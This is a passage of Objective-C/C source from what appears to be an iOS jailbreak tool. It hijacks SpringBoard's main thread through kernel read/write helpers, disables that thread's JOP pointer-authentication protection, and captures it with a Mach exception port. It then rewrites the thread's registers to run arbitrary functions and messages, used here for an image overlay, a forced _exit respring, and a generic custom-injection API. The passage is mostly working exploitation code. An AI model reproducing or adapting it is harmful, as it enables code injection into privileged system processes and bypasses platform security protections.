        NSLog(@"[rc] demo: phase 1 done, restoring for run-loop checkin");
        rc_session_stop(&s, 8000);
        usleep((useconds_t)RC_PHASE_PAUSE_US);
        if (!rc_session_resume(&s)) goto out;
    }
    if (progress) progress(2);

    // ---- phase 2: image view ----
    uint64_t pathStr = rc_msg(&s, strCls, "stringWithUTF8String:", 1,
                              buf, 0, 0, 0);
    uint64_t img = pathStr ?
        rc_msg(&s, imgCls, "imageWithContentsOfFile:", 1, pathStr, 0, 0, 0) : 0;
    if (!img) {
        // Sandbox could not read the bundle: fall back to an SF Symbol so the
        // demo still proves the chain end to end.
        uint64_t sfName = rc_msg(&s, strCls, "stringWithUTF8String:", 1,
                                 buf + offStar, 0, 0, 0);
        uint64_t symCfg = 0;
        if (cfgCls) {
            rc_session_call(&s, difftimeFn, (uint64_t[]){100, 0}, 2, 8000);
            symCfg = rc_msg(&s, cfgCls, "configurationWithPointSize:", 0,
                            0, 0, 0, 0);
        }
        img = symCfg ?
            rc_msg(&s, imgCls, "systemImageNamed:withConfiguration:", 2,
                   sfName, symCfg, 0, 0) :
            rc_msg(&s, imgCls, "systemImageNamed:", 1, sfName, 0, 0, 0);
    }
    NSLog(@"[rc] demo: path=%#llx img=%#llx", pathStr, img);
    if (!img) goto out;
    // The bundled PNG is 200x200 pixels: load it as a 2x image so the view
    // is 100x100 points and the sprite is crisp on a 2x display.
    if (imgCls) {
        uint64_t cg = rc_msg(&s, img, "CGImage", 0, 0, 0, 0, 0);
        if (cg) {
            rc_session_call(&s, difftimeFn, (uint64_t[]){2, 0}, 2, 8000);
            uint64_t scaled = rc_msg(&s, imgCls,
                "imageWithCGImage:scale:orientation:", 2, cg, 0, 0, 0);
            NSLog(@"[rc] demo: cg=%#llx scaled=%#llx", cg, scaled);
            if (scaled) img = scaled;
        }
    }
    uint64_t iv = rc_msg(&s, ivCls, "alloc", 0, 0, 0, 0, 0);
    iv = rc_msg(&s, iv, "initWithImage:", 1, img, 0, 0, 0);
    if (!iv) goto out;
    rc_msg(&s, win, "addSubview:", 1, iv, 0, 0, 0);
    uint64_t layer = rc_msg(&s, iv, "layer", 0, 0, 0, 0, 0);
    uint64_t keyX = rc_msg(&s, strCls, "stringWithUTF8String:", 1,
                           buf + offKeyX, 0, 0, 0);
    uint64_t keyY = rc_msg(&s, strCls, "stringWithUTF8String:", 1,
                           buf + offKeyY, 0, 0, 0);
    uint64_t animX = keyX ? rc_msg(&s, animCls, "animationWithKeyPath:", 1,
                                   keyX, 0, 0, 0) : 0;
    uint64_t n50 = rc_msg(&s, numCls, "numberWithInt:", 1, 50, 0, 0, 0);
    if (animX && n50) rc_msg(&s, animX, "setFromValue:", 1, n50, 0, 0, 0);
    uint64_t n325 = rc_msg(&s, numCls, "numberWithInt:", 1, 325, 0, 0, 0);
    if (krw_uses_socket_carrier() && runLoopFn && runLoopMode) {
        rc_session_call(&s, difftimeFn, (uint64_t[]){1, 0}, 2, 8000);
        rc_session_call(&s, runLoopFn, (uint64_t[]){runLoopMode, 0}, 2, 8000);
    } else {
        NSLog(@"[rc] demo: phase 2 done, restoring for run-loop checkin");
        rc_session_stop(&s, 8000);
        usleep((useconds_t)RC_PHASE_PAUSE_US);
        if (!rc_session_resume(&s)) goto out;
    }
    if (progress) progress(3);

    // ---- phase 3: configure, add, and reveal both bounces in one commit ----
    if (animX && n325) rc_msg(&s, animX, "setToValue:", 1, n325, 0, 0, 0);
    rc_session_call(&s, atofFn, (uint64_t[]){buf + offDurX}, 1, 8000);
    if (animX) rc_msg(&s, animX, "setDuration:", 0, 0, 0, 0, 0);
    rc_session_call(&s, difftimeFn, (uint64_t[]){1000000000, 0}, 2, 8000);
    if (animX) rc_msg(&s, animX, "setRepeatDuration:", 0, 0, 0, 0, 0);
    if (animX) rc_msg(&s, animX, "setAutoreverses:", 1, 1, 0, 0, 0);
    uint64_t timing = 0;
    if (timingCls && linearName) {
        timing = rc_msg(&s, timingCls, "functionWithName:", 1, linearName,
                        0, 0, 0);
    }
    if (animX && timing) {
        rc_msg(&s, animX, "setTimingFunction:", 1, timing, 0, 0, 0);
    }
    uint64_t keyBX = rc_msg(&s, strCls, "stringWithUTF8String:", 1,
                            buf + offKeyBX, 0, 0, 0);
    // The horizontal animation is added in this final phase, in the same
    // transaction that makes the window visible.  An animation committed
    // while the window is still hidden is dropped by the target's repeated
    // run-loop restores (device-observed: a hidden-commit X animation never
    // ran, while the Y animation added together with setHidden: did).
    uint64_t animY = keyY ? rc_msg(&s, animCls, "animationWithKeyPath:", 1,
                                   keyY, 0, 0, 0) : 0;
    if (animY && n50) rc_msg(&s, animY, "setFromValue:", 1, n50, 0, 0, 0);
    uint64_t n617 = rc_msg(&s, numCls, "numberWithInt:", 1, 617, 0, 0, 0);
    if (animY && n617) rc_msg(&s, animY, "setToValue:", 1, n617, 0, 0, 0);
    rc_session_call(&s, atofFn, (uint64_t[]){buf + offDurY}, 1, 8000);
    if (animY) rc_msg(&s, animY, "setDuration:", 0, 0, 0, 0, 0);
    rc_session_call(&s, difftimeFn, (uint64_t[]){1000000000, 0}, 2, 8000);
    if (animY) rc_msg(&s, animY, "setRepeatDuration:", 0, 0, 0, 0, 0);
    if (animY) rc_msg(&s, animY, "setAutoreverses:", 1, 1, 0, 0, 0);
    if (animY && timing) {
        rc_msg(&s, animY, "setTimingFunction:", 1, timing, 0, 0, 0);
    }
    uint64_t keyBY = rc_msg(&s, strCls, "stringWithUTF8String:", 1,
                            buf + offKeyBY, 0, 0, 0);
    if (layer && animX && keyBX) {
        rc_msg(&s, layer, "addAnimation:forKey:", 2, animX, keyBX, 0, 0);
    }
    if (layer && animY && keyBY) {
        rc_msg(&s, layer, "addAnimation:forKey:", 2, animY, keyBY, 0, 0);
    }
    rc_msg(&s, win, "setHidden:", 1, 0, 0, 0, 0);
    RCRecordOverlayWindow(livePid, win);
    ok = 1;
    NSLog(@"[rc] demo: overlay installed win=%#llx iv=%#llx", win, iv);

out:
    if (s.exPort) {
        if (s.havePending) rc_session_stop(&s, 8000);
        if (!g_rcSessionUnsafe) {
            rc_install_actions(thread, tro, MACH_PORT_NULL);
        }
        mach_port_destruct(mach_task_self(), s.exPort, 0, 0);
    }
    NSLog(@"[rc] demo done ok=%d", ok);
    return ok ? 0 : -1;
}

static BOOL rc_is_overlay_window(rc_session *s, uint64_t w,
                                 uint64_t winCls, uint64_t ivCls,
                                 NSSet<NSNumber *> *tracked)
{
    if (!w) return NO;
    if ([tracked containsObject:@(w)]) return YES;
    uint64_t exactWin = rc_msg(s, w, "isMemberOfClass:", 1, winCls, 0, 0, 0);
    if ((exactWin & 0xff) == 0) return NO;
    uint64_t interact = rc_msg(s, w, "isUserInteractionEnabled", 0, 0, 0, 0, 0);
    if ((interact & 0xff) != 0) return NO;
    uint64_t subs = rc_msg(s, w, "subviews", 0, 0, 0, 0, 0);
    uint64_t subCount = subs ? rc_msg(s, subs, "count", 0, 0, 0, 0, 0) : 0;
    if (subCount != 1) return NO;
    uint64_t sub0 = rc_msg(s, subs, "firstObject", 0, 0, 0, 0, 0);
    if (!sub0) return NO;
    uint64_t exactIV = rc_msg(s, sub0, "isMemberOfClass:", 1, ivCls, 0, 0, 0);
    return (exactIV & 0xff) != 0;
}

static int rc_hide_windows_in_array(rc_session *s, uint64_t wins,
                                    uint64_t winCls, uint64_t ivCls,
                                    NSSet<NSNumber *> *tracked)
{
    if (!wins) return 0;
    uint64_t count = rc_msg(s, wins, "count", 0, 0, 0, 0, 0);
    if (count == 0 || count > 128) return 0;
    int removed = 0;
    for (uint64_t i = 0; i < count; ++i) {
        uint64_t w = rc_msg(s, wins, "objectAtIndex:", 1, i, 0, 0, 0);
        if (!rc_is_overlay_window(s, w, winCls, ivCls, tracked)) continue;
        uint64_t subs = rc_msg(s, w, "subviews", 0, 0, 0, 0, 0);
        uint64_t sub0 = subs ? rc_msg(s, subs, "firstObject", 0, 0, 0, 0, 0) : 0;
        if (sub0) {
            uint64_t layer = rc_msg(s, sub0, "layer", 0, 0, 0, 0, 0);
            if (layer) rc_msg(s, layer, "removeAllAnimations", 0, 0, 0, 0, 0);
            rc_msg(s, sub0, "removeFromSuperview", 0, 0, 0, 0, 0);
        }
        rc_msg(s, w, "setHidden:", 1, 1, 0, 0, 0);
        rc_msg(s, w, "setWindowScene:", 1, 0, 0, 0, 0);
        ++removed;
    }
    return removed;
}

int rc_hide_overlay(void (^progress)(NSInteger stage))
{
    int removed = -1;
    jbinfo_initialize_boot_constants();
    if (progress) progress(0);

    pid_t livePid = RCDemoPIDForName("SpringBoard");
    uint64_t proc = rc_proc_by_name("SpringBoard");
    if (!proc || livePid <= 1) return -1;
    uint64_t task = proc_task(proc);
    uint32_t pid = rc32_safe(proc + RC_LAYOUT->proc_pid);
    uint64_t threads[16];
    int n = rc_task_threads2(task, threads, 16);
    uint64_t thread = n > 0 ? threads[0] : 0;
    uint64_t tro = thread ? rc_tro_of(thread) : 0;
    if (n < 1 || !tro || pid != (uint32_t)livePid ||
        RCDemoPIDForName("SpringBoard") != livePid) return -1;

    g_rcMsgSend = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "objc_msgSend");
    uint64_t appCls = rc_nsclass("UIApplication");
    uint64_t winCls = rc_nsclass("UIWindow");
    uint64_t wsCls = rc_nsclass("UIWindowScene");
    uint64_t ivCls = rc_nsclass("UIImageView");
    if (!g_rcMsgSend || !appCls || !winCls || !ivCls) return -1;

    NSSet<NSNumber *> *tracked = RCLoadTrackedOverlayWindows(livePid);
    rc_session s;
    if (!rc_session_start(&s, thread, tro, task)) return -1;
    if (progress) progress(1);

    removed = 0;
    uint64_t app = rc_msg(&s, appCls, "sharedApplication", 0, 0, 0, 0, 0);
    if (app) {
        uint64_t scenesSet = rc_msg(&s, app, "connectedScenes", 0, 0, 0, 0, 0);
        uint64_t scenes = scenesSet ?
            rc_msg(&s, scenesSet, "allObjects", 0, 0, 0, 0, 0) : 0;
        uint64_t scCount = scenes ?
            rc_msg(&s, scenes, "count", 0, 0, 0, 0, 0) : 0;
        for (uint64_t si = 0; si < scCount && si < 16; ++si) {
            uint64_t sc = rc_msg(&s, scenes, "objectAtIndex:", 1, si, 0, 0, 0);
            if (!sc) continue;
            if (wsCls) {
                uint64_t isWS = rc_msg(&s, sc, "isKindOfClass:", 1, wsCls,
                                       0, 0, 0);
                if ((isWS & 0xff) == 0) continue;
            }
            uint64_t wins = rc_msg(&s, sc, "windows", 0, 0, 0, 0, 0);
            removed += rc_hide_windows_in_array(&s, wins, winCls, ivCls,
                                                tracked);
        }
        uint64_t appWins = rc_msg(&s, app, "windows", 0, 0, 0, 0, 0);
        removed += rc_hide_windows_in_array(&s, appWins, winCls, ivCls,
                                            tracked);
    }
    RCClearTrackedOverlayWindows();

    if (s.exPort) {
        if (s.havePending) rc_session_stop(&s, 8000);
        if (!g_rcSessionUnsafe) {
            rc_install_actions(thread, tro, MACH_PORT_NULL);
        }
        mach_port_destruct(mach_task_self(), s.exPort, 0, 0);
    }
    NSLog(@"[rc] hide_overlay done removed=%d", removed);
    return removed;
}

int rc_respring(BOOL (^preReplyCleanup)(void))
{
    jbinfo_initialize_boot_constants();
    pid_t livePid = RCDemoPIDForName("SpringBoard");
    uint64_t proc = rc_proc_by_name("SpringBoard");
    if (!proc || livePid <= 1) return -1;
    uint64_t task = proc_task(proc);
    uint32_t pid = rc32_safe(proc + RC_LAYOUT->proc_pid);
    uint64_t threads[16];
    int n = rc_task_threads2(task, threads, 16);
    uint64_t thread = n > 0 ? threads[0] : 0;
    uint64_t tro = thread ? rc_tro_of(thread) : 0;
    if (n < 1 || !tro || pid != (uint32_t)livePid ||
        RCDemoPIDForName("SpringBoard") != livePid) return -1;

    uint64_t exitFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "_exit");
    if (!exitFn) return -1;

    rc_session s;
    if (!rc_session_start(&s, thread, tro, task)) return -1;
    if (!s.havePending) {
        rc_install_actions(thread, tro, MACH_PORT_NULL);
        mach_port_destruct(mach_task_self(), s.exPort, 0, 0);
        return -1;
    }

    rc_exception_message exc = s.pending;
    s.havePending = NO;
    rc_thread_state64 st = exc.threadState;
    st.__x[0] = 0;
    st.__pc = rc_callable_address(exitFn);
    st.__lr = RC_FAKE_LR;
    if (!rc_target_clear_in_mach_exception(s.thread)) {
        mach_port_destruct(mach_task_self(), s.exPort, 0, 0);
        return -1;
    }

    if (preReplyCleanup && !preReplyCleanup()) {
        rc_reply_with_state(&exc, &s.original);
        mach_port_destruct(mach_task_self(), s.exPort, 0, 0);
        return -1;
    }

    RCClearTrackedOverlayWindows();
    rc_reply(&exc, &st);
    mach_port_destruct(mach_task_self(), s.exPort, 0, 0);
    return 0;
}

typedef struct {
    rc_session *session;
    uint64_t difftimeFn;
    uint64_t runLoopFn;
    uint64_t runLoopMode;
} RCLegacyCustomCtx;

static uint64_t RCLegacyOpsNSClass(void *raw, const char *name, NSError **error) {
    (void)raw;
    uint64_t cls = rc_nsclass(name);
    if (!cls && error && !*error) {
        *error = [NSError errorWithDomain:@"ASTRA.RC" code:10
                                 userInfo:@{NSLocalizedDescriptionKey: [NSString stringWithFormat:@"Missing class %s", name]}];
    }
    return cls;
}

static uint64_t RCLegacyOpsSel(void *raw, const char *name) {
    (void)raw;
    return rc_sell(name);
}

static BOOL RCLegacyOpsSendMsg(void *raw, uint64_t receiver, const char *selector,
                               unsigned argCount, uint64_t a0, uint64_t a1,
                               uint64_t a2, uint64_t a3, uint64_t *result,
                               NSError **error) {
    RCLegacyCustomCtx *ctx = raw;
    if (!ctx || !ctx->session || !ctx->session->havePending ||
        ctx->session->lastCallFaulted || argCount > 4) {
        if (error) *error = [NSError errorWithDomain:@"ASTRA.RC" code:11
                                            userInfo:@{NSLocalizedDescriptionKey: @"Invalid Legacy RemoteCall state"}];
        return NO;
    }
    uint64_t r = rc_msg(ctx->session, receiver, selector, (int)argCount, a0, a1, a2, a3);
    if (!ctx->session->havePending || ctx->session->lastCallFaulted) {
        if (error) {
            NSString *msg = ctx->session->lastCallFaulted
                ? [NSString stringWithFormat:@"SpringBoard fault at msg %s (exc=%u pc=0x%llx addr=0x%llx)",
                   selector, ctx->session->lastFaultExc, ctx->session->lastFaultPC, ctx->session->lastFaultAddr]
                : [NSString stringWithFormat:@"Legacy msg %s aborted session", selector];
            *error = [NSError errorWithDomain:@"ASTRA.RC" code:12
                                     userInfo:@{NSLocalizedDescriptionKey: msg}];
        }
        return NO;
    }
    if (result) *result = r;
    return YES;
}

static BOOL RCLegacyOpsCallFn(void *raw, uint64_t localFnAddr,
                              unsigned argCount, const uint64_t *args,
                              uint64_t *result, NSError **error) {
    RCLegacyCustomCtx *ctx = raw;
    if (!ctx || !ctx->session || !ctx->session->havePending ||
        ctx->session->lastCallFaulted || !localFnAddr || argCount > 8) {
        if (error) *error = [NSError errorWithDomain:@"ASTRA.RC" code:13
                                            userInfo:@{NSLocalizedDescriptionKey: @"Invalid Legacy call state"}];
        return NO;
    }
    uint64_t r = rc_session_call(ctx->session, localFnAddr, args, (int)argCount, 8000);
    if (!ctx->session->havePending || ctx->session->lastCallFaulted) {
        if (error) {
            NSString *msg = ctx->session->lastCallFaulted
                ? [NSString stringWithFormat:@"SpringBoard fault at fn=0x%llx (exc=%u pc=0x%llx addr=0x%llx)",
                   localFnAddr, ctx->session->lastFaultExc, ctx->session->lastFaultPC, ctx->session->lastFaultAddr]
                : @"Legacy function call aborted session";
            *error = [NSError errorWithDomain:@"ASTRA.RC" code:14
                                     userInfo:@{NSLocalizedDescriptionKey: msg}];
        }
        return NO;
    }
    if (result) *result = r;
    return YES;
}

static BOOL RCLegacyOpsPhasePause(void *raw, NSString *label, NSError **error) {
    (void)label;
    RCLegacyCustomCtx *ctx = raw;
    if (!ctx || !ctx->session || !ctx->session->havePending || ctx->session->lastCallFaulted) {
        return NO;
    }

    if (krw_uses_socket_carrier() && ctx->difftimeFn && ctx->runLoopFn && ctx->runLoopMode) {
        uint64_t diffArgs[2] = {1, 0};
        rc_session_call(ctx->session, ctx->difftimeFn, diffArgs, 2, 8000);
        if (!ctx->session->havePending || ctx->session->lastCallFaulted) {
            if (error) *error = [NSError errorWithDomain:@"ASTRA.RC" code:15
                                                userInfo:@{NSLocalizedDescriptionKey: @"Legacy pause difftime failed"}];
            return NO;
        }
        uint64_t rlArgs[2] = {ctx->runLoopMode, 0};
        rc_session_call(ctx->session, ctx->runLoopFn, rlArgs, 2, 8000);
        if (!ctx->session->havePending || ctx->session->lastCallFaulted) {
            if (error) *error = [NSError errorWithDomain:@"ASTRA.RC" code:16
                                                userInfo:@{NSLocalizedDescriptionKey: @"Legacy runloop pause failed"}];
            return NO;
        }
        return YES;
    }

    rc_session_stop(ctx->session, 8000);
    usleep((useconds_t)RC_PHASE_PAUSE_US);
    if (!rc_session_resume(ctx->session)) {
        if (error) *error = [NSError errorWithDomain:@"ASTRA.RC" code:17
                                            userInfo:@{NSLocalizedDescriptionKey: @"Legacy resume failed after phase pause"}];
        return NO;
    }
    return YES;
}

static uint64_t rc_find_ro_shared_cache_lr(void)
{
    static const char *const kSyms[] = {
        "kCFRunLoopDefaultMode",
        "kCFAllocatorDefault",
        "NSFoundationVersionNumber",
    };
    for (size_t i = 0; i < sizeof(kSyms) / sizeof(kSyms[0]); ++i) {
        void *sym = dlsym(RTLD_DEFAULT, kSyms[i]);
        if (!sym) continue;
        uint64_t addr = (uint64_t)(uintptr_t)sym;
        if ((addr & 3ULL) != 0) continue;
        vm_address_t rAddr = (vm_address_t)addr;
        vm_size_t rSize = 0;
        vm_region_basic_info_data_64_t info = {0};
        mach_msg_type_number_t count = VM_REGION_BASIC_INFO_COUNT_64;
        mach_port_t obj = MACH_PORT_NULL;
        kern_return_t kr = vm_region_64(mach_task_self(), &rAddr, &rSize,
                                        VM_REGION_BASIC_INFO_64,
                                        (vm_region_info_t)&info,
                                        &count, &obj);
        if (MACH_PORT_VALID(obj)) mach_port_deallocate(mach_task_self(), obj);
        if (kr != KERN_SUCCESS) continue;
        if ((vm_address_t)addr < rAddr || (vm_address_t)addr + 8 > rAddr + rSize) continue;
        if ((info.protection & (VM_PROT_READ | VM_PROT_WRITE | VM_PROT_EXECUTE)) != VM_PROT_READ) continue;
        uint32_t word = 0;
        memcpy(&word, sym, sizeof(word));
        if (word == 0xaa1d03fdU) continue;
        return addr;
    }
    return 0;
}

int rc_run_custom_session(RCSpringBoardSessionBlock setupBlock,
                          void (^logger)(NSString *line),
                          NSError **error)
{
    #define RC_UI_LOG(fmt, ...) do { \
        NSString *_rcLine = [NSString stringWithFormat:fmt, ##__VA_ARGS__]; \
        NSLog(@"%@", _rcLine); \
        if (logger) logger(_rcLine); \
    } while (0)

    if (!setupBlock) return -1;
    jbinfo_initialize_boot_constants();
    if (!rc_compat_init()) {
        if (error) *error = [NSError errorWithDomain:@"ASTRA.RC" code:18
                                            userInfo:@{NSLocalizedDescriptionKey: @"Legacy compatibility layout unavailable (rc_compat_init)"}];
        return -1;
    }

    pid_t livePid = RCDemoPIDForName("SpringBoard");
    uint64_t proc = rc_proc_by_name("SpringBoard");
    if (!proc || livePid <= 1) {
        if (error) *error = [NSError errorWithDomain:@"ASTRA.RC" code:1
                                            userInfo:@{NSLocalizedDescriptionKey: [NSString stringWithFormat:@"SpringBoard process not found (pid=%d proc=0x%llx)", livePid, proc]}];
        return -1;
    }
    uint64_t task = proc_task(proc);
    uint32_t pid = rc32_safe(proc + RC_LAYOUT->proc_pid);
    uint64_t threads[16];
    int n = task ? rc_task_threads2(task, threads, 16) : 0;
    uint64_t thread = n > 0 ? threads[0] : 0;
    uint64_t tro = thread ? rc_tro_of(thread) : 0;
    RC_UI_LOG(@"[RC] SpringBoard pid=%u/%d threads=%d thread=%#llx tro=%#llx",
              pid, livePid, n, thread, tro);
    if (n < 1 || !tro || pid != (uint32_t)livePid ||
        RCDemoPIDForName("SpringBoard") != livePid) {
        if (error) *error = [NSError errorWithDomain:@"ASTRA.RC" code:2
                                            userInfo:@{NSLocalizedDescriptionKey: [NSString stringWithFormat:@"SpringBoard thread unavailable (task=0x%llx n=%d tro=0x%llx pid=%u/%d)", task, n, tro, pid, livePid]}];
        return -1;
    }

    g_rcMsgSend = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "objc_msgSend");
    if (!g_rcMsgSend) {
        if (error) *error = [NSError errorWithDomain:@"ASTRA.RC" code:3
                                            userInfo:@{NSLocalizedDescriptionKey: @"objc_msgSend lookup failed"}];
        return -1;
    }

    rc_session s;
    memset(&s, 0, sizeof(s));
    s.thread = thread;
    s.tro = tro;
    s.task = task;

    if (!rc_target_disable_user_jop(thread)) {
        RC_UI_LOG(@"[RC] Lỗi: rc_target_disable_user_jop thất bại");
        if (error) *error = [NSError errorWithDomain:@"ASTRA.RC" code:4
                                            userInfo:@{NSLocalizedDescriptionKey: @"SpringBoard JOP disable failed"}];
        return -1;
    }
    RC_UI_LOG(@"[RC] JOP disabled OK -> đang cài exception port...");

    s.exPort = rc_create_exception_port();
    if (!s.exPort || !rc_install_actions(thread, tro, s.exPort)) {
        RC_UI_LOG(@"[RC] Lỗi: rc_install_actions thất bại (exPort=%#x)", s.exPort);
        if (s.exPort) mach_port_destruct(mach_task_self(), s.exPort, 0, 0);
        if (error) *error = [NSError errorWithDomain:@"ASTRA.RC" code:4
                                            userInfo:@{NSLocalizedDescriptionKey: @"Legacy RemoteCall install_actions failed"}];
        return -1;
    }
    RC_UI_LOG(@"[RC] Exception port đã gắn -> đang dừng main thread...");

    if (!rc_inject_guard(thread, task)) {
        RC_UI_LOG(@"[RC] Lỗi: rc_inject_guard thất bại");
        if (!g_rcSessionUnsafe) rc_install_actions(thread, tro, MACH_PORT_NULL);
        mach_port_destruct(mach_task_self(), s.exPort, 0, 0);
        if (error) *error = [NSError errorWithDomain:@"ASTRA.RC" code:4
                                            userInfo:@{NSLocalizedDescriptionKey: @"Legacy RemoteCall inject_guard failed"}];
        return -1;
    }

    rc_exception_message exc;
    if (!rc_wait_exception(s.exPort, &exc, 250)) {
        if (krw_uses_socket_carrier()) {
            rc_kick_cpu_ast_if_needed(thread);
        }
        if (!rc_wait_exception(s.exPort, &exc, 10000)) {
            RC_UI_LOG(@"[RC] Lỗi: SpringBoard main thread không phản hồi EXC_GUARD");
            if (!g_rcSessionUnsafe) rc_install_actions(thread, tro, MACH_PORT_NULL);
            mach_port_destruct(mach_task_self(), s.exPort, 0, 0);
            if (error) *error = [NSError errorWithDomain:@"ASTRA.RC" code:4
                                                userInfo:@{NSLocalizedDescriptionKey: @"SpringBoard did not trap EXC_GUARD"}];
            return -1;
        }
    }
    if (exc.exception != RC_EXC_GUARD_TYPE) {
        RC_UI_LOG(@"[RC] Lỗi: unexpected init exception %u", exc.exception);
        rc_reply(&exc, &exc.threadState);
        if (!g_rcSessionUnsafe) rc_install_actions(thread, tro, MACH_PORT_NULL);
        mach_port_destruct(mach_task_self(), s.exPort, 0, 0);
        if (error) *error = [NSError errorWithDomain:@"ASTRA.RC" code:4
                                            userInfo:@{NSLocalizedDescriptionKey: @"Unexpected initial exception from SpringBoard"}];
        return -1;
    }
    s.original = exc.threadState;
    s.haveOriginal = YES;
    s.pending = exc;
    s.havePending = YES;
    RC_UI_LOG(@"[RC] Phiên đã giữ main thread (pc=%#llx)", s.original.__pc);

    // Arm a readable non-executable LR sentinel so ARC epilogues
    // (objc_autoreleaseReturnValue callerAcceptsOptimizedReturn) can read
    // *(uint32_t *)LR without faulting while RET still traps cleanly.
    // Strategy 1: verified VM_PROT_READ shared-cache constant address (zero heap alloc/setjmp).
    // Strategy 2: fallback calloc(1, 0x4000) + memset zero page (zero setjmp).
    uint64_t difftimeFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "difftime");
    uint64_t callocFn   = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "calloc");
    uint64_t memsetFn   = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "memset");
    BOOL safeLRReady = NO;

    uint64_t roCacheLR = rc_find_ro_shared_cache_lr();
    if (roCacheLR && difftimeFn) {
        RC_UI_LOG(@"[RC] Thử safeLR RO shared-cache=%#llx...", roCacheLR);
        s.fakeLR = roCacheLR;
        uint64_t dArgs[2] = {1, 0};
        rc_session_call(&s, difftimeFn, dArgs, 2, 8000);
        if (s.havePending && !s.lastCallFaulted) {
            safeLRReady = YES;
            RC_UI_LOG(@"[RC] Đã xác thực safeLR RO=%#llx!", s.fakeLR);
        } else {
            RC_UI_LOG(@"[RC] safeLR RO faulted (exc=%u pc=%#llx addr=%#llx) -> fallback calloc",
                      s.lastFaultExc, s.lastFaultPC, s.lastFaultAddr);
            s.fakeLR = 0;
            s.lastCallFaulted = NO;
        }
    }

    if (!safeLRReady && callocFn && memsetFn && difftimeFn && s.havePending) {
        RC_UI_LOG(@"[RC] Thử safeLR calloc(16KB)...");
        uint64_t cArgs[2] = {1, 0x4000};
        uint64_t safePage = rc_session_call(&s, callocFn, cArgs, 2, 8000);
        if (s.havePending && !s.lastCallFaulted && safePage) {
            rc_session_call(&s, memsetFn, (uint64_t[]){safePage, 0, 0x4000}, 3, 8000);
            if (s.havePending && !s.lastCallFaulted) {
                s.fakeLR = safePage + 0x10;
                uint64_t dArgs[2] = {1, 0};
                rc_session_call(&s, difftimeFn, dArgs, 2, 8000);
                if (s.havePending && !s.lastCallFaulted) {
                    safeLRReady = YES;
                    RC_UI_LOG(@"[RC] Đã xác thực safeLR calloc=%#llx!", s.fakeLR);
                }
            }
        }
    }

    if (!safeLRReady) {
        RC_UI_LOG(@"[RC] Lỗi safeLR (exc=%u pc=%#llx addr=%#llx) -> khôi phục an toàn",
                  s.lastFaultExc, s.lastFaultPC, s.lastFaultAddr);
        if (error) {
            *error = [NSError errorWithDomain:@"ASTRA.RC" code:5
                                     userInfo:@{NSLocalizedDescriptionKey: [NSString stringWithFormat:@"safeLR sentinel failed (exc=%u pc=0x%llx addr=0x%llx)",
                                         s.lastFaultExc, s.lastFaultPC, s.lastFaultAddr]}];
        }
        if (s.havePending) rc_session_stop(&s, 8000);
        if (!g_rcSessionUnsafe) rc_install_actions(thread, tro, MACH_PORT_NULL);
        mach_port_destruct(mach_task_self(), s.exPort, 0, 0);
        return -1;
    }

    void *rlModeSym = dlsym(RTLD_DEFAULT, "kCFRunLoopDefaultMode");
    RCLegacyCustomCtx ctx = {
        .session = &s,
        .difftimeFn = difftimeFn,
        .runLoopFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "CFRunLoopRunInMode"),
        .runLoopMode = rlModeSym ? *(uint64_t *)rlModeSym : 0,
    };
    RCSpringBoardSessionOps ops = {
        .ctx = &ctx,
        .nsClass = RCLegacyOpsNSClass,
        .sel = RCLegacyOpsSel,
        .sendMsg = RCLegacyOpsSendMsg,
        .callFn = RCLegacyOpsCallFn,
        .phasePause = RCLegacyOpsPhasePause,
    };

    BOOL ok = setupBlock(&ops, error);
    if (s.lastCallFaulted) ok = NO;

    if (s.exPort) {
        if (s.havePending) rc_session_stop(&s, 8000);
        if (!g_rcSessionUnsafe) {
            rc_install_actions(thread, tro, MACH_PORT_NULL);
        }
        mach_port_destruct(mach_task_self(), s.exPort, 0, 0);
    }
    return ok ? 0 : -1;
    #undef RC_UI_LOG
}
